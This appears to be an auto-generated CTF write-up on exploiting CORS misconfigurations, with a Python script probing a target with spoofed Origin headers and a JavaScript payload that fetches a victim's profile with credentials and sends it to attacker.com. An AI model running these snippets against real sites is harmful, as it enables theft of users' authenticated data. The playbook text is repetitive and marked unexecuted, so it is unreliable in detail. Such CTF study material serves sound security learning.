# CTF Web - OAuth, SAML & Infrastructure Auth Attacks - CORS Misconfiguration

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5C7BA52D2B6187AF`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/auth-infra.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-infra.md#cors-misconfiguration
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

Key insight: CORS (Cross-Origin Resource Sharing) is exploitable when Access-Control-Allow-Origin reflects the Origin header AND Access-Control-Allow-Credentials: true. Check for subdomain matching (*.target.com accepts evil-target.com), null origin acceptance (sandbox iframe), and prefix/suffix matching bugs.

## Concept

Apply the documented CORS Misconfiguration technique when a challenge shows the same pattern.

## Objective

Apply the documented CORS Misconfiguration technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- Key insight: CORS (Cross-Origin Resource Sharing) is exploitable when Access-Control-Allow-Origin reflects the Origin header AND Access-Control-Allow-Credentials: true. Check for s
- CORS Misconfiguration

## Tools

python

## Phases

### analysis: Recognize CORS Misconfiguration

Key insight: CORS (Cross-Origin Resource Sharing) is exploitable when Access-Control-Allow-Origin reflects the Origin header AND Access-Control-Allow-Credentials: true. Check for subdomain matching (*.target.com accepts evil-target.com), null origin acceptance (sandbox iframe), and prefix/suffix matching bugs.

### exploitation: CORS Misconfiguration

Apply the documented cors misconfiguration technique with challenge-specific parameters and inspect the result.

```python
# Test for reflected Origin
import requests

targets = [
    "https://evil.com",
    "https://target.com.evil.com",
    "null",
    "https://target.com%60.evil.com",
]

for origin in targets:
    r = requests.get("https://target.com/api/sensitive",
                     headers={"Origin": origin})
    acao = r.headers.get("Access-Control-Allow-Origin", "")
    acac = r.headers.get("Access-Control-Allow-Credentials", "")
    if origin in acao or acao == "*":
        print(f"[!] Reflected: {origin} -> ACAO: {acao}, ACAC: {acac}")
```

### analysis: CORS Misconfiguration (implementation 2)

Apply the documented cors misconfiguration technique with challenge-specific parameters and inspect the result.

```javascript
// Exploit: steal data via CORS misconfiguration
// Host on attacker server, victim visits this page
fetch('https://target.com/api/user/profile', {
    credentials: 'include'
}).then(r => r.json()).then(data => {
    fetch('https://attacker.com/steal?data=' + btoa(JSON.stringify(data)));
});
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/auth-infra.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-infra.md#cors-misconfiguration

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
